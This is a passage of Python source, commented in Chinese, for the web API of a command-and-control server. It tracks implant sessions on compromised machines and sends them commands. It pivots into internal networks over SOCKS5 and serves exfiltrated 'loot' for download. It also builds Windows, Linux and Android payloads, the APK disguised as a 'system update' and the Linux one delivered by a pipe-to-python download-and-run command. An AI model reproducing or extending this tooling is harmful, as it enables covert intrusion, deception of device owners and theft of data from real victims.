                「CORS policy」，排查成本极高。这个项目之前已经因为
                「不问就加限制」被要求删过一次白名单，不再犯。

                预检不允许带 Authorization，所以 do_OPTIONS 必须在
                鉴权之前放行，见 dispatch。
                """
                self.send_header("Access-Control-Allow-Origin", "*")
                self.send_header("Access-Control-Allow-Methods",
                                 "GET, POST, PUT, DELETE, HEAD, OPTIONS")
                self.send_header("Access-Control-Allow-Headers",
                                 "Authorization, Content-Type, X-Requested-With")
                self.send_header("Access-Control-Max-Age", "600")
                # 下载类接口的文件名在 Content-Disposition 里，浏览器里
                # 用 fetch 取的话默认读不到这个头，前端拿不到文件名。
                self.send_header("Access-Control-Expose-Headers",
                                 "Content-Disposition, Content-Length")

            def _send(self, code, body, ctype="application/json"):
                if isinstance(body, (dict, list)):
                    body = json.dumps(body, ensure_ascii=False).encode()
                elif isinstance(body, str):
                    body = body.encode()
                # 显式声明 charset=utf-8。JSON 规范里浏览器默认按 UTF-8 解，
                # 但 curl / PowerShell 看到裸 application/json 会退回
                # ISO-8859-1，中文提示全变乱码。诊断信息必须在协议层钉死编码。
                if ctype.startswith("application/json") or ctype.startswith("text/"):
                    if "charset=" not in ctype:
                        ctype += "; charset=utf-8"
                self.send_response(code)
                self.send_header("Content-Type", ctype)
                self.send_header("Content-Length", str(len(body)))
                self.send_header("Cache-Control", "no-store")
                self._cors_headers()
                self.end_headers()
                # HEAD 只回头部，绝不写 body。写了会被客户端当成下一个响应
                # 的开头，keep-alive 连接上后续请求全部错位。
                # Content-Length 保留，RFC 允许 HEAD 带 GET 时的长度。
                if self.command != "HEAD":
                    self.wfile.write(body)

            def _auth(self):
                h = self.headers.get("Authorization", "")
                if h.startswith("Bearer ") and _ct_eq(h[7:], api.token):
                    return True
                return False

            def _stream(self, blob, fname):
                """发送一个二进制下载响应。

                三条下载路径（/dl/ 票据、/api/loot/、/api/payloads/）
                原本各写一份「发头 + 写 body + 断线处理」，只有 /dl/ 那份
                是对的。差异都是实打实踩过的坑：

                  * HEAD 必须只回头部。写了 body 的话，这段字节会被
                    客户端当成下一个响应的开头，keep-alive 上后续请求
                    全部错位。
                  * 客户端中途断开（取消下载 / 下载器分段）抛
                    BrokenPipeError / ConnectionResetError。不能
                    让它冒到 dispatch，那里会尝试往同一个断开的 socket
                    写 500，二次抛错，每个取消都刷一串 traceback。
                  * Content-Disposition 用 RFC 5987 的 filename*=UTF-8''，
                    中文文件名才不会在 Windows 上下成一堆乱码。

                返回 True 表示字节已完整写出，False 表示客户端断了。
                调用方可以据此决定「要不要排期删除服务端副本」。
                """
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(blob)))
                self.send_header("Content-Disposition",
                                 "attachment; filename*=UTF-8''%s"
                                 % urllib.parse.quote(fname))
                self.send_header("Cache-Control", "no-store")
                self._cors_headers()
                self.end_headers()
                if self.command == "HEAD":
                    return True
                try:
                    self.wfile.write(blob)
                    self.wfile.flush()
                    return True
                except (BrokenPipeError, ConnectionResetError):
                    return False

            def _stream_path(self, fp, fname):
                """按文件路径流式发送下载响应，不把整个文件读进内存。

                _stream(blob) 适合小对象（截图、配置），但三条下载路径
                （/dl/ 票据、/api/loot/、/api/payloads/）拿的是磁盘文件，
                载荷 45~80 KB 无所谓，loot 可能是几百 MB 的导出包。
                原先统一 `fh.read()` 全量读入，再整块 write，峰值内存
                等于文件大小 ×2（bytes 一份 + socket 缓冲一份），
                同时开几个大文件下载就能把服务端 RSS 打爆。

                这里改成 64 KB 分块 + 每块单独捕获断连。语义与 _stream 一致：
                返回 True 表示完整写出，False 表示客户端中途断开。
                """
                try:
                    total = os.path.getsize(fp)
                except OSError:
                    return False

                # Range 支持。没有它，任何断点续传、任何下载器的分段请求
                # 都会退化成「整个文件重下一遍」——loot 动辄几百 MB，
                # 传到 90% 断一次就得从头再来。
                #
                # 只实现单区间 bytes=a-b（多区间要拼 multipart/byteranges，
                # 客户端极少用，实现成本与收益不成比例）。不合法或越界
                # 一律按 RFC 7233 回 416 + Content-Range: bytes */total。
                start, end = 0, total - 1
                partial = False
                rng = self.headers.get("Range")
                if rng and total > 0:
                    m = re.match(r"^\s*bytes\s*=\s*(\d*)\s*-\s*(\d*)\s*$", rng)
                    if m:
                        g1, g2 = m.group(1), m.group(2)
                        if not g1 and not g2:
                            m = None            # "bytes=-" 无意义
                        elif not g1:
                            # bytes=-500 表示「最后 500 字节」
                            n = int(g2)
                            if n <= 0:
                                m = None
                            else:
                                start = max(0, total - n)
                                end = total - 1
                                partial = True
                        else:
                            start = int(g1)
                            end = int(g2) if g2 else total - 1
                            if end >= total:
                                end = total - 1
                            if start > end or start >= total:
                                m = None
                            else:
                                partial = True
                    if m is None:
                        self.send_response(416)
                        self.send_header("Content-Range", "bytes */%d" % total)
                        self.send_header("Content-Length", "0")
                        self._cors_headers()
                        self.end_headers()
                        return False

                length = end - start + 1 if total > 0 else 0
                self.send_response(206 if partial else 200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(length))
                self.send_header("Content-Disposition",
                                 "attachment; filename*=UTF-8''%s"
                                 % urllib.parse.quote(fname))
                self.send_header("Cache-Control", "no-store")
                # 声明可续传，下载器看到这个才会尝试 Range
                self.send_header("Accept-Ranges", "bytes")
                if partial:
                    self.send_header("Content-Range",
                                     "bytes %d-%d/%d" % (start, end, total))
                self._cors_headers()
                self.end_headers()
                if self.command == "HEAD":
                    return True
                try:
                    with open(fp, "rb") as fh:
                        fh.seek(start)
                        left = length
                        while left > 0:
                            chunk = fh.read(min(65536, left))
                            if not chunk:
                                break
                            self.wfile.write(chunk)
                            left -= len(chunk)
                    self.wfile.flush()
                    return True
                except (BrokenPipeError, ConnectionResetError):
                    return False
                except OSError:
                    # 文件在发送途中被 schedule_delete 回收 / 被外部删除。
                    # 头部已经发出去了，改不了状态码，只能断流让客户端感知。
                    return False

            def _body(self):
                """读取并解析 JSON 请求体。

                三个必须挡住的坑：
                  1. Content-Length 是客户端给的任意字符串，`int()` 直接抛
                     ValueError，一个 `curl -H 'Content-Length: abc'`
                     就能让线程栈里冒出 500 + traceback，日志被刷脏。
                  2. 没有上限。上传接口按 base64 收 96 MB 文件，线上体积
                     约 128 MB；再往上就该 413，而不是把内存吃光。
                  3. rfile.read(n) 在客户端半路断开时返回短包，
                     json.loads 会失败并被静默吞成 {}，调用方看到的是
                     「参数缺失」而不是「连接断了」，排查方向完全错。

                失败时抛 BodyError 而不是返回 {}：返回空字典会让调用方
                把「协议层错误」误报成「缺少参数」，操作员拿到的提示
                指向错误的方向。dispatch 统一把它翻译成 4xx。
                """
                raw_len = (self.headers.get("Content-Length") or "0").strip()
                try:
                    n = int(raw_len)
                except (TypeError, ValueError):
                    raise BodyError(400, "Content-Length 非法: %r" % raw_len)
                if n < 0:
                    raise BodyError(400, "Content-Length 非法: %r" % raw_len)
                if n == 0:
                    return {}
                if n > self._MAX_BODY:
                    # 不读、直接拒。调用方必须 close_connection，
                    # 否则残留的请求体字节会被当成下一个请求解析。
                    self.close_connection = True
                    raise BodyError(413, "请求体过大（%d 字节，上限 %d）"
                                    % (n, self._MAX_BODY))
                raw = self.rfile.read(n)
                if len(raw) != n:
                    raise BodyError(400, "请求体不完整（收到 %d / 声明 %d）"
                                    % (len(raw), n))
                try:
                    return json.loads(raw.decode("utf-8"))
                except Exception as exc:
                    raise BodyError(400, "JSON 解析失败: %s" % exc)

            # ---------------------------------------------------- 路由 --
            def do_GET(self):
                api.dispatch(self, "GET")

            # 必须显式实现 do_HEAD：BaseHTTPRequestHandler 对未实现的
            # 方法一律回 501。而 /dl/<ticket> 的语义里 HEAD 是有意义的
            # 下载器、杀软的「先探一下」、curl -I 都会先发 HEAD，
            # 501 会让它们直接判定链接不可用，根本不会发起真正的 GET。
            def do_HEAD(self):
                api.dispatch(self, "HEAD")

            def do_POST(self):
                api.dispatch(self, "POST")

            def do_DELETE(self):
                api.dispatch(self, "DELETE")

            # 浏览器发跨域 JSON 请求之前会先发一条 OPTIONS 预检，
            # 不带 Authorization（预检本身不允许带自定义头）。
            # 不实现它，BaseHTTPRequestHandler 直接回 501，浏览器就把
            # 整个请求判为失败，前端只会看到「CORS 错误」四个字，
            # 完全看不出真实原因是服务端没认这个方法。
            def do_OPTIONS(self):
                api.dispatch(self, "OPTIONS")

        httpd = _ExclusiveHTTPServer((self.cfg.api_host, self.cfg.api_port), Handler)
        httpd.daemon_threads = True
        self._httpd = httpd
        threading.Thread(target=httpd.serve_forever, daemon=True).start()
        return httpd

    def stop(self):
        if self._httpd:
            self._httpd.shutdown()

    # -------------------------------------------------------------- 分发 --
    # ------------------------------------------------------- 登录失败限速 --
    LOGIN_WINDOW_MS = 15 * 60 * 1000     # 统计窗口 15 分钟
    LOGIN_MAX_FAIL = 10                  # 窗口内允许的失败次数
    LOGIN_MAX_IPS = 4096                 # 计数表上限，防换 IP 撑内存

    # 反代后必须从转发头取真实 IP。
    #
    # 原先只读 h.client_address[0]，直连时是对的；但前面挂一层 Caddy
    # 之后，所有请求的对端都塌缩成 127.0.0.1：登录限速、多 IP 检测会
    # 全部失效——一次误锁就把操作员自己锁死，而攻击者换 IP 也毫无成本。
    #
    # 但转发头不能无条件信任。X-Forwarded-For / X-Real-IP 都是客户端
    # 可以随手伪造的明文头，无条件采信等于让任何人用一个假头就绕过限速。
    # 所以只有 TCP 对端确实落在可信反代网段时才采信；公网直连的请求
    # 一律用 socket 层源地址，忽略所有转发头。
    #
    # 网段而不是精确 IP：Caddy 跑在 deploy_default 网桥（172.18.0.0/16）
    # 里，容器重启后 IP 会变，写死单个地址会在下次重启时静默失效。
    # 整个 172.16.0.0/12 是 docker 私有段，公网路由不可达，外部伪造
    # 不了这个源地址；能在这个段内起容器的已经是 root，无从防范也无需防范。
    TRUSTED_PROXIES = ("127.0.0.1", "::1", "::ffff:127.0.0.1")
    TRUSTED_NETS = ("172.16.0.0/12",)

    def _is_trusted_proxy(self, peer):
        if peer in self.TRUSTED_PROXIES:
            return True
        try:
            addr = ipaddress.ip_address(peer)
        except ValueError:
            return False
        for net in self.TRUSTED_NETS:
            try:
                if addr in ipaddress.ip_network(net):
                    return True
            except ValueError:
                continue
        return False

    def _client_ip(self, h):
        peer = (h.client_address[0] if h.client_address else "") or ""
        if not self._is_trusted_proxy(peer):
            return peer or "?"
        # Cloudflare 场景优先 CF-Connecting-IP：CF 边缘会覆盖这个头，
        # 客户端自己塞的值会被丢掉，是整条链上唯一可信的来源。
        for name in ("CF-Connecting-IP", "X-Real-IP"):
            val = (h.headers.get(name) or "").strip()
            if val:
                return val
        xff = (h.headers.get("X-Forwarded-For") or "").strip()
        if xff:
            # 取最左一段：那是原始客户端，右边依次是各级代理。
            first = xff.split(",")[0].strip()
            if first:
                return first
        return peer

    def _login_prune(self, ip, now):
        """丢掉窗口外的失败记录；顺手做表容量保护。"""
        hist = [t for t in self._login_fails.get(ip, ()) if now - t < self.LOGIN_WINDOW_MS]
        if hist:
            self._login_fails[ip] = hist
        else:
            self._login_fails.pop(ip, None)
        # 表满了就整体清空。这里不做 LRU，清空的代价只是「锁定期
        # 重置一次」，而被刷爆的代价是进程 OOM，两者不对等。
        if len(self._login_fails) > self.LOGIN_MAX_IPS:
            self._login_fails.clear()
        return hist

    def _login_fail(self, ip):
        """记一次失败。返回 True 表示该 IP 已超阈值。"""
        now = int(time.time() * 1000)
        with self._login_lock:
            hist = self._login_prune(ip, now)
            hist.append(now)
            self._login_fails[ip] = hist
            return len(hist) > self.LOGIN_MAX_FAIL

    def _login_locked(self, ip):
        """该 IP 是否处于锁定期。只读，不产生副作用。

        用 >= 而不是 >：语义是「失败满 10 次即锁，第 11 次请求开始回
        429」。写成 > 会变成「第 11 次仍放行、第 12 次才锁」，比声明
        的阈值多放一次，这种差一在安全控制上不能含糊。
        """
        now = int(time.time() * 1000)
        with self._login_lock:
            hist = self._login_prune(ip, now)
            return len(hist) >= self.LOGIN_MAX_FAIL

    def _login_ok(self, ip):
        """登录成功清空该 IP 的失败记录，避免正常操作员被自己误锁。"""
        with self._login_lock:
            self._login_fails.pop(ip, None)

    def dispatch(self, h, method):
        url = urllib.parse.urlparse(h.path)
        path = url.path.rstrip("/") or "/"
        qs = urllib.parse.parse_qs(url.query)
        ip = self._client_ip(h)

        if path == "/api/login" and method == "POST":
            # _body() 必须自己兜住 BodyError。
            #
            # try/except 只包住了 _route()，而登录这一支在它之前就调用了
            # _body()。`curl -d '{bad json'` 会让 BodyError 冒到
            # BaseHTTPRequestHandler，连接被重置，客户端拿到
            # "Connection reset by peer" 而不是 400。浏览器里则是登录按钮
            # 一直转圈、没有任何提示。
            try:
                body = h._body()
            except BodyError as exc:
                return h._send(exc.code, {"error": exc.msg})
            if not isinstance(body, dict):
                return h._send(400, {"error": "请求体必须是 JSON 对象"})
            pwd = body.get("password", "")
            if not isinstance(pwd, str):
                return h._send(400, {"error": "password 必须是字符串"})
            # 锁定检查必须在验证口令之前。
            #
            # 原先我把它放在失败分支里，结果锁定期内只要口令正确就照样
            # 放行，攻击者只要撞对一次就绕过封锁，而且「正确口令能不能
            # 进」本身就是一个可观测信号，等于把限速器变成口令预言机。
            # 现在锁定期间一律 429，不区分口令对错。
            if self._login_locked(ip):
                return h._send(429, {"error": "失败次数过多，请 15 分钟后再试"})
            # 运算符优先级陷阱：原写法是
            #   `pwd and pwd == api_password or pwd == token`
            # Python 解析成 `(pwd and pwd == api_password) or (pwd == token)`，
            # 逻辑碰巧没错，但可读性极差，且一旦有人把 api_password 配成
            # 空串就会变成「空密码登录」的隐患。显式加括号并把空值挡掉。
            configured = self.cfg.get("api_password") or ""
            ok = bool(pwd) and ((configured and _ct_eq(pwd, configured))
                                or _ct_eq(pwd, self.token))
            if ok:
                self._login_ok(ip)
                return h._send(200, {"token": self.token, "server": self.cfg.server_name})
            self._login_fail(ip)
            return h._send(401, {"error": "认证失败"})

        if path == "/ws":
            return self._ws_upgrade(h)

        # 跨域预检必须在这里结束，不能落到下面的鉴权。
        #
        # 浏览器发 OPTIONS 时**不允许**带 Authorization 头——这是规范
        # 规定，不是我们配错了。所以一旦把预检放进鉴权，浏览器永远拿
        # 401，图形界面连一个请求都发不出去，控制台只会显示一句
        # 「CORS 错误」。预检本身不含任何业务数据，回 204 就行。
        if method == "OPTIONS":
            # 204 按 RFC 7230 不能带 body。_send 会写 Content-Length: 2
            # 和那个 "{}"，严格的客户端（部分 Electron / 老 WebView）
            # 会把这 2 字节当成下一个响应的开头，keep-alive 上后续
            # 请求全部错位。这里手写响应头，不走 _send。
            h.send_response(204)
            h._cors_headers()
            h.send_header("Content-Length", "0")
            h.end_headers()
            return

        if path in ("/", "/console"):
            return self._console(h)

        # 一次性下载票据：唯一一条不需要 API token 的路径。
        # 放在鉴权之前，因为它的整个存在意义就是「命令行里不放 token」。
        # 安全性由 token 本身保证：18 字节 urlsafe 随机、绑定单文件、
        # 10 分钟过期、最多取 3 次。取满即销毁。
        if path.startswith("/dl/"):
            # 票据下载：唯一一条不需要 Authorization 的接口。
            #
            # 票据本身是 capabilities（secrets.token_urlsafe(18)），
            # 命令里因此不含 API token，否则 token 会立刻出现在目标机的
            # ps / shell history / 代理日志里。
            if method not in ("GET", "HEAD"):
                return h._send(405, {"error": "仅支持 GET"})
            tok = urllib.parse.unquote(path[len("/dl/"):]).strip()
            fp, name = self.take_share(tok, consume=(method != "HEAD"))
            if not fp:
                return h._send(404, {"error": "链接无效或已过期"})
            # 走 _stream_path 而不是先 fh.read() 再 _stream：
            # 票据指向的可能是几百 MB 的 loot 包，全量读入会让服务端
            # 峰值内存翻倍。不存在 / 读失败由 _stream_path 内部处理。
            if not os.path.isfile(fp):
                return h._send(404, {"error": "链接无效或已过期"})
            return h._stream_path(fp, name)

        if not h._auth():
            # 浏览器里 <a download> / <img src> 无法附加 Authorization 头，
            # 所以额外允许 ?token=xxx 的查询串鉴权。
            #
            # 这条口子只在「控制台可直达」时成立。现在控制台绑 0.0.0.0 + 仅
            # 反代网段可达，token 走 HTTPS 且 Caddy 侧已配 Cache-Control
            # no-store、日志不落 query，风险可接受；但换取的是 token 会出现在
            # 浏览器历史与反代 access log 里。若要彻底关掉，需要把前端所有
            # <a download>/<img> 改成 fetch + Blob URL（会改动 9 处），
            # 属于功能变更，等确认后再动。
            qtok = (qs.get("token") or [""])[0]
            if not (qtok and _ct_eq(qtok, self.token)):
                return h._send(401, {"error": "未授权"})

        try:
            return self._route(h, method, path, qs)
        except BodyError as exc:
            return h._send(exc.code, {"error": exc.msg})
        except KeyError as exc:
            return h._send(404, {"error": str(exc)})
        except Exception as exc:
            return h._send(500, {"error": "%s: %s" % (type(exc).__name__, exc)})

    def _route(self, h, method, path, qs):
        srv = self.server

        if path == "/api/ping":
            return h._send(200, {"ok": True, "ts": now_ms(), "server": self.cfg.server_name})

        if path == "/api/sessions":
            return h._send(200, {"sessions": [_jsonable(s.info()) for s in srv.registry.all()]})

        if path.startswith("/api/sessions/"):
            sid = path.split("/")[3]
            sess = srv.registry.get(sid)
            if not sess:
                raise KeyError("会话不存在")
            if method == "DELETE":
                srv.registry.remove(sid, "operator kill")
                srv.store.mark_dead(sid)
                return h._send(200, {"ok": True})
            return h._send(200, _jsonable(sess.info()))

        if path == "/api/packs":
            from . import plugins
            return h._send(200, {"packs": [
                {"name": n, "desc": d, "cmds": c, "size": s}
                for n, d, c, s in plugins.listing()]})

        # ---- 跳板（SOCKS5）目标会话 ----
        # 不指定时 SocksServer 会退化成「取第一个 TCP 会话」，多会话并存时
        # 会走到错误的机器上。这两个端点让操作员显式钉住出口会话。
        if path == "/api/pivot" and method == "POST":
            body = h._body()
            sid = (body.get("session") or "").strip()
            if not sid:
                self.cfg.set("_socks_target", "")
                return h._send(200, {"ok": True, "target": "",
                                     "note": "已清除，回退到「第一个存活 TCP 会话」"})
            sess = srv.registry.get(sid)
            if not sess:
                raise KeyError("会话不存在: " + sid)
            if not sess.alive:
                raise ValueError("会话已离线: " + sid)
            if sess.transport != "tcp":
                raise ValueError("该会话是 %s 传输，SOCKS 流需要 tcp 长连接" % sess.transport)
            self.cfg.set("_socks_target", sid)
            return h._send(200, {"ok": True, "target": sid})

        if path == "/api/pivot":
            cur = self.cfg.get("_socks_target") or ""
            live = [s.info() for s in srv.registry.all() if s.alive]
            return h._send(200, {"target": cur,
                                 "port": self.cfg.get("_socks_port") or 0,
                                 "bind": self.cfg.get("_socks_bind") or "127.0.0.1",
                                 "user": self.cfg.get("_socks_user") or "",
                                 "pass": self.cfg.get("_socks_pass") or "",
                                 "live": _jsonable(live)})

        if path == "/api/pivot/test" and method == "POST":
            # 真跑一次 SOCKS5 握手 + CONNECT，验证「本机 -> 植入体 -> 目标内网」
            # 这条链路是通的。不实际建这条流，只回「配置看起来没问题」是骗人的：
            # 流开不起来的原因有十几种（会话半死、植入体连不上、目标端口不通），
            # 只有握手拿到 REP=0 才算真的能用。
            body = h._body()
            sid = (body.get("session") or "").strip() or (self.cfg.get("_socks_target") or "")
            port = _int(body.get("port"), 445, 1, 65535)
            host = (body.get("host") or "").strip()
            sport = self.cfg.get("_socks_port") or 0
            if not sport:
                return h._send(200, {"ok": False,
                                     "detail": "服务端启动时没开 SOCKS 端口，用 --socks 1080 重启"})
            # 会话兜底必须和 SocksServer._handle 一致：指定了 session 就用它，
            # 没指定或指定的已不在线就自动挑第一个 alive 的 tcp 会话。
            # 早期这里直接 registry.get("") 得 None 就报「没有可用的 TCP 会话」，
            # 而真实链路能跑通，于是出现测试说不可用、实际却能用。
            sess = srv.registry.get(sid) if sid else None
            if sess is None or not sess.alive or sess.transport != "tcp":
                live = [s for s in srv.registry.all()
                        if s.alive and s.transport == "tcp"]
                if not live:
                    return h._send(200, {"ok": False,
                                         "detail": "没有可用的 TCP 会话（HTTP/DNS 会话不支持跳板）"})
                sess = live[0]
            if not host:
                # 默认测「目标机自己的回环」而不是它的公网出口 IP。
                #
                # 不能用 sess.ip：目标机从内网连自己的公网出口 IP 会被
                # hairpin NAT 挡住，运营商普遍不启用，结果链路明明通、
                # 测试永远报 timed out。连 127.0.0.1:445 才是对 SOCKS 全链
                # 是否可用的正确探针，它由植入体在本机发起，不经过 NAT。
                host = "127.0.0.1"
            try:
                c = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                c.settimeout(12)
                c.connect(("127.0.0.1", int(sport)))
                # 认证协商必须和 SocksServer._handle 对称。服务端配了账号密码
                # （--socks-bind 0.0.0.0 时强制启用）后，只提供 0x00 的客户端
                # 会拿到 0x05 0xFF 被拒，测试永远报「SOCKS 服务端拒绝握手」。
                s_user = self.cfg.get("_socks_user") or ""
                s_pass = self.cfg.get("_socks_pass") or ""
                if s_user and s_pass:
                    c.sendall(b"\x05\x01\x02")
                    if c.recv(2) != b"\x05\x02":
                        c.close()
                        return h._send(200, {"ok": False,
                                             "detail": "SOCKS 服务端没选用户名密码认证"})
                    ub, pb = s_user.encode(), s_pass.encode()
                    c.sendall(b"\x01" + bytes([len(ub)]) + ub
                              + bytes([len(pb)]) + pb)
                    if c.recv(2) != b"\x01\x00":
                        c.close()
                        return h._send(200, {"ok": False,
                                             "detail": "SOCKS 认证失败（账号密码与服务端不一致）"})
                else:
                    c.sendall(b"\x05\x01\x00")
                    if c.recv(2) != b"\x05\x00":
                        c.close()
                        return h._send(200, {"ok": False,
                                             "detail": "SOCKS 服务端拒绝握手"})
                try:
                    hb = socket.inet_aton(host)
                    req = b"\x05\x01\x00\x01" + hb
                except OSError:
                    nb = host.encode("latin-1")[:255]
                    req = b"\x05\x01\x00\x03" + bytes([len(nb)]) + nb
                req += struct.pack(">H", port)
                c.sendall(req)
                rep = c.recv(10)
                c.close()
                if len(rep) < 2:
                    return h._send(200, {"ok": False, "detail": "SOCKS 应答被截断"})
                code = rep[1]
                names = {0: "成功", 1: "一般故障", 2: "规则禁止", 3: "网络不可达",
                         4: "主机不可达", 5: "连接被拒绝", 6: "TTL 过期",
                         7: "不支持的命令", 8: "不支持的地址类型"}
                ok = (code == 0)
                return h._send(200, {
                    "ok": ok,
                    "detail": "%s:%d -> %s" % (host, port, names.get(code, "REP=%d" % code)),
                })
            except Exception as ex:
                return h._send(200, {"ok": False, "detail": "异常: %s" % ex})

        if path == "/api/extend" and method == "POST":
            body = h._body()
            sid = body.get("session")
            name = (body.get("pack") or "").strip().lower()
            if not sid or not name:
                return h._send(400, {"error": "缺少 session / pack"})
            from . import plugins
            got = plugins.packed(name)
            if not got:
                return h._send(400, {"error": "未知能力包: %s" % name,
                                     "available": plugins.names()})
            pname, comp, raw_len = got
            tid = srv.task(sid, "extend", {
                "action": "load",
                "name": pname,
                "src": comp,
            })
            return h._send(200, {"task_id": tid, "pack": pname,
                                 "raw_size": raw_len, "compressed": len(comp)})

        if path == "/api/task" and method == "POST":
            body = h._body()
            sid = body.get("session")
            cmd = body.get("cmd")
            if not sid or not cmd:
                return h._send(400, {"error": "缺少 session / cmd"})
            args = body.get("args") or {}
            # 二进制参数走 base64 通道
            #   JSON 无法直接承载 bytes，upload 这类命令需要把文件内容
            #   塞进 args。调用方传 data_b64（base64 字符串），这里还原成
            #   bytes 再进队列，植入体侧收到的就是真正的 byte[]。
            if isinstance(args, dict) and "data_b64" in args:
                try:
                    args = dict(args)
                    args["data"] = base64.b64decode(args.pop("data_b64"))
                except Exception as exc:
                    return h._send(400, {"error": "data_b64 解码失败: %s" % exc})
            tid = srv.task(sid, cmd, args)
            return h._send(200, {"task_id": tid})

        if path.startswith("/api/task/"):
            # 裸 int() 会让 GET /api/task/abc 一路冒到 dispatch 变成 500
            # 「ValueError: invalid literal for int()」，而真实原因是路径
            # 写错了。用 _int 兜成 0，下面 get_task(0) 找不到就直接 404。
            tid = _int(path.rsplit("/", 1)[-1], 0)
            t = srv.store.get_task(tid)
            if not t:
                raise KeyError("任务不存在")
            # 二进制安全通道
            #   默认把 output 按文本解码，方便浏览器 / curl 直接看 shell 回显。
            #   但 download / grab 的正文是任意二进制，走 _txt() 会被 UTF-8
            #   解码器替换非法字节，体积膨胀且数据不可逆。
            #   带 ?b64=1 时改走 base64，由调用方自己解码。
            want_b64 = (qs.get("b64") or ["0"])[0] in ("1", "true", "yes")
            if want_b64:
                raw = t.get("output") or b""
                if isinstance(raw, str):
                    raw = raw.encode("utf-8", "surrogatepass")
                t["output"] = base64.b64encode(bytes(raw)).decode()
                t["output_b64"] = True
            elif t.get("output"):
                t["output"] = _txt(t["output"])
            if isinstance(t.get("args"), (bytes, bytearray, memoryview)):
                try:
                    t["args"] = codec.unpack(bytes(t["args"]))
                except Exception:
                    t["args"] = {}
            return h._send(200, _jsonable(t))

        if path == "/api/tasks":
            sid = (qs.get("session") or [None])[0]
            # limit 夹在 1..1000。前端只传 session，但 curl / 脚本会带 limit；
            # 早期没有上限，?limit=99999999 会把整张表连同 output 全读进内存。
            lim = _int((qs.get("limit") or ["200"])[0], 200, 1, 1000)
            # 默认不带 output（表格用不到，带上会让单次响应膨胀到几十 MB）。
            # 需要正文时走 /api/task/<id>。
            with_out = (qs.get("output") or ["0"])[0] in ("1", "true", "yes")
            rows = srv.store.list_tasks(sid, limit=lim, with_output=with_out)
            return h._send(200, {"tasks": [_jsonable(t) for t in rows]})

        if path == "/api/events":
            # 同上：?since=abc 不该是 500。_int 失败时回落到 0（从头推）。
            eid = _int((qs.get("since") or ["0"])[0], 0, 0)
            return h._send(200, {"events": srv.store.events_since(eid)})

        if path == "/api/builds":
            if method == "GET":
                return h._send(200, {"builds": srv.store.list_builds()})
            body = h._body()
            # host 缺失时补配置里的默认域名，而不是让 BuildSpec 静默落到
            # 127.0.0.1。后者会生成一个只有本机能连的载荷——构建成功、
            # 文件也能跑，就是永远不上线，排查时最容易走错方向。
            if not (body.get("host") or "").strip():
                body["host"] = srv.cfg.get("default_payload_host") or ""
            lang = (body.get("lang") or "cs").lower()
            if lang == "cs":
                from .cs_builder import build_cs
                body.setdefault("icon", "")
                body.setdefault("console", False)
                result = build_cs(srv, body)
                # 同名重新构建时撤掉上一次排下的删除定时器
                # 定时器只认路径不认文件身份，否则会误删刚生成的新产物。
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                # 之前漏了这一行：cs 分支直接 return，控制台拿到的响应里
                # 没有 download_url / oneliner，Windows 轨的「一行命令」
                # 永远不出现（Linux 轨有，Windows 没有，是个明显的不一致）。
                self._attach_oneliner(h, result, "windows")
                return h._send(200, _jsonable(result))
            if lang == "apk":
                from .android_builder import build_apk
                body.setdefault("pkg", "com.android.systemupdate")
                body.setdefault("label", "系统更新")
                result = build_apk(srv, body)
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                self._attach_oneliner(h, result, "android")
                return h._send(200, _jsonable(result))
            if lang in ("linux", "sh", "elf"):
                # Linux 轨：产出单 .py（内嵌 lzma zipapp + 自落盘 stub）。
                # .pyz 无法被 `curl ... | python3 -` 管道执行，而「一行命令
                # 下载即运行」正是这条轨存在的唯一理由。
                from .linux_builder import build_linux
                result = build_linux(srv, body)
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                self._attach_oneliner(h, result, "linux")
                return h._send(200, _jsonable(result))
            # 曾经的兜底是 build_implant（Python 单文件/PyInstaller exe 轨）。
            # 那条轨要求目标机自带 python 或塞进 9MB 运行时，实战里没人选，
            # 已整体移除。这里改成明确报错，避免未知 lang 静默落到别的轨上
            # 产出一个后缀与预期不符的文件。
            return h._send(400, {"error": "未知 lang=%s，可选 cs / linux / apk"
                                          % lang})

        if path == "/api/loot":
            # 必须走 transfer.list_loot：它做了目录不存在判断，并把 grab 产生
            # 的子目录也列出来（带 dir=True 和文件数）。直接 os.listdir 时
            # 全新部署的 loot 目录根本不存在，控制台一打开就 500。
            from . import transfer
            return h._send(200, {"loot": transfer.list_loot(srv)})

        # ---------------------------------------------------- loot 下载 --
        if path.startswith("/api/loot/"):
            name = urllib.parse.unquote(path[len("/api/loot/"):])
            from . import transfer
            try:
                fp = transfer.loot_path(srv, name)
            except transfer.TransferError as exc:
                return h._send(404, {"error": str(exc)})

            if method == "DELETE":
                # 文件可能已被另一个操作员/清理脚本删掉，或正被下载占用
                # （Windows 上会 PermissionError）。删失败不该变成 500
                # 操作员看到的是「点删除没反应，还弹个红字」，而实际状态
                # 是「本来就没有了」。
                try:
                    if os.path.isdir(fp):
                        import shutil
                        shutil.rmtree(fp, ignore_errors=True)
                    else:
                        os.remove(fp)
                except FileNotFoundError:
                    pass
                except OSError as exc:
                    return h._send(400, {"error": "删除失败: %s" % exc})
                return h._send(200, {"ok": True})

            if os.path.isdir(fp) or (qs.get("zip") or ["0"])[0] in ("1", "true"):
                # 目录 / 显式要 zip：内存里打一个包再吐出去，不落临时文件
                import io
                import zipfile
                buf = io.BytesIO()
                with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
                    if os.path.isdir(fp):
                        for root, _dirs, files in os.walk(fp):
                            for f in files:
                                full = os.path.join(root, f)
                                rel = os.path.relpath(full, fp)
                                zf.write(full, rel.replace(os.sep, "/"))
                    else:
                        zf.write(fp, os.path.basename(fp))
                blob = buf.getvalue()
                fname = os.path.basename(fp.rstrip("\\/")) + ".zip"
                return h._stream(blob, fname)
            else:
                # 单文件下载走流式，理由同 /dl/：loot 包可能很大。
                if not os.path.isfile(fp):
                    return h._send(404, {"error": "文件不存在"})
                return h._stream_path(fp, os.path.basename(fp))

        # ----------------------------------------------------- 远程文件 --
        if path == "/api/ls" and method == "POST":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            return self._ls(h, body)

        # ------------------------------------------------- 已有载荷列表 --
        if path.startswith("/api/bait/"):
            bdir = os.path.join(os.path.dirname(self.cfg.path), "payloads", "_bait")
